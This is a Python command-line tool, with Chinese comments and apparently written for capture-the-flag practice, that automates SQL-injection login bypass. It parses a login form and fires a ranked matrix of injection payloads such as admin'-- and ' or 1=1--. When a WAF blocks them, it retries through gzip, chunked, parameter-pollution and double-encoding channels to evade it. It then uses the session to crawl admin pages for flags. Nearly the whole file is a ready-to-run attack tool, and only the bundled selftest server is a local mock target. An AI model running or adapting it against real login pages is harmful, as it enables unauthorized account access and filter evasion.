#!/usr/bin/env python3
"""login_bypass —— 登录注入 payload 矩阵执行器(单文件;实战教训工具化)。

定位:waffp 回答「WAF 封/放什么」,本工具回答「哪一发直接登进去」。
e1 系四题复盘:最终全是 admin'-- 变体,但每题仍手写 curl+肉眼判 302,
~15 分钟/题。本工具把「payload 矩阵 × 编码通道 × 命中判定 × 旗跟进」
一条命令化,目标 <1 分钟/题。

流程:
  1. 基线:必错凭据 → 记录 (status/body/Set-Cookie)
  2. 矩阵:按「WAF 零防护→强防护」排序的 payload 清单逐发(命中即停):
     注释族(-- / -- x / # / --x / -- -)→ 恒真族(or 1=1 / '1'='1 /
     username like username / or username / ||)→ 混合族
  3. 通道重试:矩阵全 403 时,取最有希望的一发走 7 通道
     (gzip/multipart/chunked/get/hpp/dblenc——网关不解压就扫)
  4. 命中判定(三形态):30x / 新增 Set-Cookie / 响应体与基线显著不同
  5. 旗跟进:命中后带 cookie 拉 Location 或常见后台页,正则抓 flag{...}

用法:
  python3 login_bypass.py --url http://h/login.php [--user admin]
      [--user-field username] [--pass-field password] [--extra 'csrf=abc']
      [--cookie 'PHPSESSID=x'] [--json] [--timeout 10] [--selftest]

auto-form(默认开启,--no-auto-form 关闭):
  先 GET 页面解析表单——自动提取 action/method/用户名字段/密码字段/hidden
  (csrf 等)/**提交键(button[name] / input[type=submit][name])** 并随每个
  请求带上。实战教训:PHP 表单 `<button name="login">` 型提交键缺失时后端
  isset 检查不过、POST 静默重渲染登录页——一切凭据/注入探测"全 200 同长"
  的头号解释。字段名参数显式给出时以参数为准。
  若矩阵全部响应与 GET 页面字节级相同,打印「疑似未进处理逻辑」诊断。
"""
import argparse
import difflib
import json
import os
import re
import sys
import threading
from http.server import BaseHTTPRequestHandler, HTTPServer

sys.path.insert(0, os.path.join(os.path.dirname(os.path.dirname(os.path.abspath(__file__))), "webprobe"))
from channels import send_channel, CHANNELS  # noqa: E402

try:
    import requests
except ImportError:  # pragma: no cover
    print("login_bypass.py needs `requests`", file=sys.stderr)
    sys.exit(2)

BLOCK_CODES = {403, 406, 412, 418, 429, 501}
FLAG_RE = re.compile(r"flag\{[^}\s]{4,}\}|FLAG\{[^}\s]{4,}\}")

# (标签, 载荷;{u}=用户名占位)——按「无 WAF→有 WAF」强度排序
PAYLOADS = [
    ("dash-sp",     "{u}'-- "),
    ("dash-x",      "{u}'-- x"),
    ("dash-plain",  "{u}'--"),
    ("hash",        "{u}'#"),
    ("hash-sp",     "{u}' #"),
    ("dash-dash-d", "{u}' -- -"),
    ("or-11",       "' or 1=1-- "),
    ("or-quote",    "' OR '1'='1"),
    ("u-or-quote",  "{u}' or '1'='1-- "),
    ("like-self",   "' or username like username"),
    ("or-col",      "' or username"),
    ("u-or-col",    "{u}' or username"),
    ("or-true",     "' or true-- "),
    ("dbl-bar",     "' || 1-- "),
    ("u-comment",   "{u}'-- -"),
    ("or11-hash",   "' or 1=1#"),
    ("paren",       "') or 1=1-- "),
    ("mix-case",    "' Or '1'='1"),
    ("nl-or",       "'%0aor 1=1-- "),
    ("cmt-or",      "'/**/or/**/1=1-- "),
]

POST_LOGIN_PATHS = ("/dashboard.php", "/dashboard", "/index.php", "/admin.php",
                    "/portal", "/admin", "/home.php", "/main")

# ---------------- auto-form:表单自动解析(正则级,够登录页用) ----------------
FORM_RE = re.compile(r"<form\b([^>]*)>(.*?)</form>", re.S | re.I)
INPUT_RE = re.compile(r"<input\b([^>]*)>", re.I)
BUTTON_RE = re.compile(r"<button\b([^>]*)>(.*?)</button>", re.S | re.I)
ATTR_RE = re.compile(
    r"([a-zA-Z-]+)\s*=\s*\"([^\"]*)\"|([a-zA-Z-]+)\s*=\s*'([^']*)'|([a-zA-Z-]+)\s*=\s*([^\s>]+)")


def _attrs(tag: str) -> dict:
    d = {}
    for m in ATTR_RE.finditer(tag):
        k = (m.group(1) or m.group(3) or m.group(5) or "").lower()
        v = m.group(2) if m.group(2) is not None else (
            m.group(4) if m.group(4) is not None else m.group(6))
        if k:
            d[k] = v
    return d


def auto_form(html: str, url: str):
    """从登录页 HTML 解析表单。

    返回 (action_url, method, user_field, pass_field, hidden_dict,
    submit_dict_or_None);找不到带密码框的表单返回 None。
    """
    from urllib.parse import urljoin
    for m in FORM_RE.finditer(html):
        fat, body = _attrs(m.group(1)), m.group(2)
        inputs = [_attrs(t.group(1)) for t in INPUT_RE.finditer(body)]
        passf = next((i["name"] for i in inputs
                      if str(i.get("type", "text")).lower() == "password"
                      and i.get("name")), None)
        if not passf:
            continue
        userf = next((i["name"] for i in inputs
                      if str(i.get("type", "text")).lower() == "text"
                      and i.get("name")), None)
        hidden = {i["name"]: i.get("value", "") for i in inputs
                  if str(i.get("type", "")).lower() == "hidden" and i.get("name")}
        submit = None
        for bt, inner in BUTTON_RE.findall(body):
            b = _attrs(bt)
            if b.get("name") and str(b.get("type", "submit")).lower() in ("submit", ""):
                submit = {b["name"]: b.get("value") or inner.strip() or "1"}
                break
        if submit is None:
            for i in inputs:
                if str(i.get("type", "")).lower() == "submit" and i.get("name"):
                    submit = {i["name"]: i.get("value") or "1"}
                    break
        action = urljoin(url, fat.get("action") or "")
        method = str(fat.get("method") or "GET").upper()
        return (action or url, method, userf or "username", passf,
                hidden, submit)
    return None


def _mk_fields(args, payload_user, pass_value):
    fields = dict(kv.split("=", 1) for kv in (args.extra or "").split(",") if kv)
    fields.update(getattr(args, "_form_extras", {}))
    fields[args.user_field] = payload_user
    fields[args.pass_field] = pass_value
    return fields


def _send(args, fields, sess):
    if getattr(args, "json", False):
        r = sess.post(args.url, json=fields, timeout=args.timeout,
                      allow_redirects=False)
    else:
        st, blen, err = send_channel(sess, args.url, fields, "urlencode",
                                     args.timeout)
        if st:
            return st, "", "", blen
        raise RuntimeError(err)
    return r.status_code, r.headers.get("Set-Cookie", ""), r.text, len(r.text)


def _norm_body(body, echo_values):
    """去掉回显的 payload 本身,让不同长度载荷可比。"""
    for v in echo_values:
        body = body.replace(v, "<E>")
    return re.sub(r"\s+", " ", body)


def run(args) -> int:
    sess = requests.Session()
    for c in args.cookie or []:
        k, _, v = c.partition("=")
        sess.cookies.set(k, v)

    # ---- auto-form:GET 登录页,解析表单(提交键/hidden/字段名/action)
    get_body = ""
    if getattr(args, "auto_form", True):
        try:
            r = sess.get(args.url, timeout=args.timeout, allow_redirects=True)
            get_body = r.text
            af = auto_form(get_body, args.url)
            if af:
                action, method, uf, pf, hidden, submit = af
                if not args.user_field:
                    args.user_field = uf
                if not args.pass_field:
                    args.pass_field = pf
                args._form_extras = dict(hidden)
                if submit:
                    args._form_extras.update(submit)
                if action and action != args.url:
                    print(f"[auto-form] action 与 --url 不同,改打 {action}")
                    args.url = action
                hs = " ".join(hidden) or "-"
                sk = ",".join(f"{k}={v[:20]}" for k, v in (submit or {}).items()) or "-"
                print(f"[auto-form] {method} user字段={args.user_field} "
                      f"pass字段={args.pass_field} hidden=[{hs}] 提交键=[{sk}]")
                if method not in ("POST", ""):
                    print(f"[auto-form] 注意: 表单 method={method},本工具按 POST 打;"
                          f"GET 型登录表单请手搓参数")
            else:
                print("[auto-form] 未找到带密码框的表单(可能 JS 渲染/非标准),"
                      "用给定/默认字段")
        except Exception as e:
            print(f"[!] auto-form GET 失败: {e}(继续用给定字段)")
    if not args.user_field:
        args.user_field = "username"
    if not args.pass_field:
        args.pass_field = "password"

    base_user = "zzq7no"
    base_fields = _mk_fields(args, base_user, "zzq7no")
    try:
        b_status, b_cookie, b_body, _ = _send(args, base_fields, sess)
    except Exception as e:
        print(f"[!] 基线请求失败: {e}(先查 URL 可达性)", file=sys.stderr)
        return 2
    b_norm = _norm_body(b_body, [base_user])
    print(f"[*] 基线: {b_status} Set-Cookie={'有' if b_cookie else '无'} "
          f"len={len(b_body)}")
    if b_status in BLOCK_CODES:
        print("[!] 基线即被拦——参数名/路径不对,或 WAF 拦所有 POST", file=sys.stderr)
        return 2

    hit = None
    identical = 0
    tried = 0
    get_norm = _norm_body(get_body, []) if get_body else None
    base_vs_get = (difflib.SequenceMatcher(None, get_norm, b_norm).ratio()
                   if get_norm is not None else 0.0)
    for tag, tpl in PAYLOADS:
        payload = tpl.replace("{u}", args.user)
        fields = _mk_fields(args, payload, "zzq7no")
        tried += 1
        try:
            st, ck, body, blen = _send(args, fields, sess)
        except Exception as e:
            print(f"  [-] {tag:12} ERR {type(e).__name__}")
            continue
        if st in BLOCK_CODES:
            print(f"  [-] {tag:12} {st} 拦截")
            continue
        norm = _norm_body(body, [payload, "zzq7no"])
        ratio = difflib.SequenceMatcher(None, b_norm, norm).ratio()
        if ratio == 1.0:
            identical += 1
        new_ck = bool(ck) and (not b_cookie or ck.split("=")[0] not in b_cookie)
        if st in (301, 302, 303, 307, 308) or new_ck or ratio < 0.82:
            print(f"  [+] {tag:12} {st} cookie={'新' if new_ck else '-'} "
                  f"diff={ratio:.2f} payload={payload!r}  <<< 疑似命中")
            hit = (payload, fields, sess)
            break
        print(f"  [.] {tag:12} {st} diff={ratio:.2f}")

    if not hit and tried and identical == tried and base_vs_get > 0.97:
        print("[!] 诊断:全部响应彼此相同且与 GET 登录页相同(base_vs_get="
              f"{base_vs_get:.2f})——POST 疑似未进处理逻辑。排查顺序:"
              f"①提交键(当前已带 {getattr(args, '_form_extras', {}) or '无'};JS 渲染表单"
              f" auto-form 拿不到,手抓包核对)②action 目标 ③字段名 ④是否需先 GET 拿"
              f"csrf cookie ⑤Content-Type(JSON/multipart)")

    if not hit:
        # 通道重试:拿注释族+恒真族两发打 7 通道
        print("[*] 矩阵未命中(或全拦)→ 通道重试:")
        for tag, tpl in (("dash-x", "{u}'-- x"), ("or-11", "' or 1=1-- ")):
            payload = tpl.replace("{u}", args.user)
            fields = _mk_fields(args, payload, "zzq7no")
            for ch in CHANNELS:
                if ch == "urlencode":
                    continue
                if getattr(args, "json", False):
                    continue
                st, blen, err = send_channel(sess, args.url, fields, ch,
                                             args.timeout)
                note = "拦截" if st in BLOCK_CODES else f"{blen}B"
                mark = "★" if st not in BLOCK_CODES and st not in (0,) else " "
                print(f"  {mark} [{tag}/{ch:9}] {st} {note} {err[:40]}")
                if st not in BLOCK_CODES and st != 0 and (
                        st in (301, 302, 303, 307, 308)):
                    print(f"[+] 通道命中: {tag} via {ch} → {payload!r}")
                    hit = (payload, fields, sess)
                    break
            if hit:
                break

    if not hit:
        print("[!] 未命中。下一步:waffp.py 画像(看具体封什么)后再回来。")
        return 1

    payload, fields, sess = hit
    # 重新发一次命中载荷拿全响应头(cookie jar 已累积)
    try:
        st, ck, body, _ = _send(args, fields, sess)
        loc = ""
        if hasattr(sess, "last_response"):
            pass
    except Exception:
        pass
    # 命中后旗跟进:常见后台页 × 当前 cookie
    print("[*] 旗跟进(带会话拉后台页):")
    found = []
    for p in POST_LOGIN_PATHS:
        url = args.url.rstrip("/") .rsplit("/", 1)[0] + p if "/" in args.url[8:] \
            else args.url.rstrip("/") + p
        try:
            r = sess.get(url, timeout=args.timeout, allow_redirects=True)
            m = FLAG_RE.search(r.text)
            tagline = f"{p} -> {r.status_code}"
            if m:
                tagline += f"  FLAG: {m.group(0)}"
                found.append(m.group(0))
            print("   " + tagline)
            if found:
                break
        except Exception:
            continue
    if found:
        print(f"\n[HIT-FLAG] {found[0]}")
    else:
        print("[*] 后台页未直接见旗;cookie 已在会话中,手工跟 Location。")
    return 0


# ---------------- selftest:埋靶服务器 ----------------
LOGIN_PAGE = """<html><body><form method="POST" action="">
<input type="text" name="username" placeholder="u">
<input type="password" name="password" placeholder="p">
<input type="hidden" name="csrf" value="tok123">
<button type="submit" name="login">登录系统</button>
</form></body></html>"""


class _MockLogin(BaseHTTPRequestHandler):
    profile = "plain"  # plain=直接注入可中 / waf=注释族全拦但 gzip 通道放行
    # submitkey=POST 缺提交键 login 时静默重渲染登录页(a-04 型);
    #            带键+csrf 正确+注入 payload 才 302

    def log_message(self, *a):
        pass

    def _block(self):
        self.send_response(403)
        self.send_header("Content-Length", "13")
        self.end_headers()
        self.wfile.write(b"403 Forbidden\n")

    def _page(self, b: str, status=200):
        self.send_response(status)
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b.encode())

    def do_POST(self):
        n = int(self.headers.get("Content-Length", 0))
        raw = self.rfile.read(n)
        if self.headers.get("Content-Encoding") == "gzip":
            import gzip
            try:
                raw = gzip.decompress(raw)
            except Exception:
                raw = b""
        import urllib.parse as up
        f = dict(up.parse_qsl(raw.decode(errors="ignore")))
        u = f.get("username", "")
        if self.profile == "submitkey":
            if f.get("login") is None:          # 缺提交键:静默重渲染
                return self._page(LOGIN_PAGE)
            if f.get("csrf") != "tok123":       # hidden 域必须带上
                return self._page("<html>csrf error</html>")
            if u.startswith("admin") and ("--" in u or "1=1" in u):
                self.send_response(302)
                self.send_header("Set-Cookie", "PHPSESSID=sk")
                self.send_header("Location", "/dashboard.php")
                self.send_header("Content-Length", "0")
                self.end_headers()
                return
            return self._page("<html>bad creds</html>")
        ok = ("--" in u and u.startswith("admin")) or "1=1" in u
        if self.profile == "waf" and (
                "--" in u or "1=1" in u or "#" in u) and \
                self.headers.get("Content-Encoding") != "gzip":
            return self._block()
        if ok:
            self.send_response(302)
            self.send_header("Set-Cookie", "PHPSESSID=selftest")
            self.send_header("Location", "/dashboard.php")
            self.send_header("Content-Length", "0")
            self.end_headers()
        else:
            self._page("<html><div class=error>Invalid username or password</div></html>")

    def do_GET(self):
        if self.path == "/dashboard.php" and "PHPSESSID" in self.headers.get("Cookie", ""):
            b = "<html>Welcome! flag{selftest-login-bypass}</html>"
        elif self.path == "/login.php" and self.profile == "submitkey":
            b = LOGIN_PAGE
        else:
            b = "<html>login</html>"
        self._page(b)


def selftest() -> int:
    ok = True
    cases = [
        ("plain", "疑似命中", dict(user_field="username", pass_field="password",
                                  auto_form=False)),
        ("waf", "通道命中", dict(user_field="username", pass_field="password",
                                auto_form=False)),
        # a-04 型:全靠 auto-form 带提交键+csrf 才能进处理逻辑
        ("submitkey", "疑似命中", dict(user_field=None, pass_field=None,
                                       auto_form=True)),
    ]
    for profile, want, kw in cases:
        srv = HTTPServer(("127.0.0.1", 0), _MockLogin)
        _MockLogin.profile = profile
        port = srv.server_address[1]
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        ap = argparse.Namespace(
            url=f"http://127.0.0.1:{port}/login.php", user="admin",
            extra="", cookie=[], timeout=5, json=False, **kw)
        import io, contextlib
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            rc = run(ap)
        out = buf.getvalue()
        passed = want in out and rc == 0
        if profile == "submitkey":
            passed = passed and "auto-form" in out and "提交键=[login=" in out
        print(f"  [{profile}] {'PASS' if passed else 'FAIL'} "
              f"(rc={rc}, 找[{want}] auto-form={'on' if kw['auto_form'] else 'off'})")
        if not passed:
            print("    ---- 输出 ----\n" + out)
        ok &= passed
        srv.shutdown()
    print("[selftest]", "全部 PASS" if ok else "存在 FAIL——禁止带病上场")
    return 0 if ok else 1


def main():
    ap = argparse.ArgumentParser(prog="login_bypass",
                                 description="登录注入 payload 矩阵执行器(auto-form)")
    ap.add_argument("--url", required=not "--selftest" in sys.argv)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--user-field", default=None,
                    help="默认 auto-form 解析;失败回退 username")
    ap.add_argument("--pass-field", default=None,
                    help="默认 auto-form 解析;失败回退 password")
    ap.add_argument("--extra", default="", help="附加表单字段 k=v,k=v")
    ap.add_argument("--cookie", action="append", help="Cookie k=v,可重复")
    ap.add_argument("--json", action="store_true", help="以 JSON 体提交")
    ap.add_argument("--no-auto-form", dest="auto_form", action="store_false",
                    help="关闭表单自动解析")
    ap.add_argument("--timeout", type=float, default=10)
    ap.add_argument("--selftest", action="store_true")
    args = ap.parse_args()
    if args.selftest:
        return selftest()
    return run(args)


if __name__ == "__main__":
    sys.exit(main())
